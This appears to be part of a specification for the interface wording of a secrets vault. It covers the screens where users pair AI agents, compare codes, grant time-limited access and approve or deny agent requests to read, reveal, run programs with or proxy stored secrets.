- **Pair an agent, code screen**: title "Pair an agent"; body "Copy this
  code to the computer where the agent runs. It works once and expires
  in 10 minutes."
- **Compare**: "Does the agent show 123 456? Approve only if the codes
  match."
- **Approve with access**: "Allow access for 1 hour" (with a length
  picker); "Agents act only while you allow access, and only within the
  permissions you give them."
- **Grant, ask mode**: "Ask me each time" / "Allow automatically, up to
  60 times an hour".
- **Agent request in Approvals**: "<agent> wants to read <item>" /
  "<agent> wants to use <item> without seeing it".
- **Reveal in Approvals** (AG13): "<agent> wants to see <item>. The
  agent's app may keep the value in its history."
- **Run in Approvals** (AG13): title "<agent> wants to run a program
  with <item>"; then "Program", "Arguments" (each in full), "Folder",
  "Secret given as" ("variable <NAME>", "standard input", "a temporary
  file"), "Other variables". Shell: "This runs a shell. The command can
  do anything with your secret." Inline code: "This runs code given on
  the command line. It can do anything with your secret." Unbound:
  "Any program could be asked for. Approve only a command you
  recognise."
- **Proxy in Approvals** (AG13): "<agent> wants to use <item> with
  <host> for <length>. The agent doesn't get it from VettID, and the
  key is sent only to <host>; if <host> can show the key, the agent can
  see it." (0.1.42; it was "The agent will not see it; the key is sent
  only to <host>.") (0.1.14) Below it, the header's name and prefix from
  `approval.pending`'s `proxy` (VAULT-MESSAGING 0.92.0), and Deny only
  when it is missing; the wording is owed with AA8. (0.1.42) That
  wording must not promise more than §4.9 "The limit, said plainly".
- **How an agent may use an item** (AG13): "Use without seeing it"
  (always on); "Run programs with it"; "Send it to an API for the
  agent"; "May be shown to agents", with "Off: the agent can use it
  without seeing it. On: the agent's app may keep the value in its
  history."
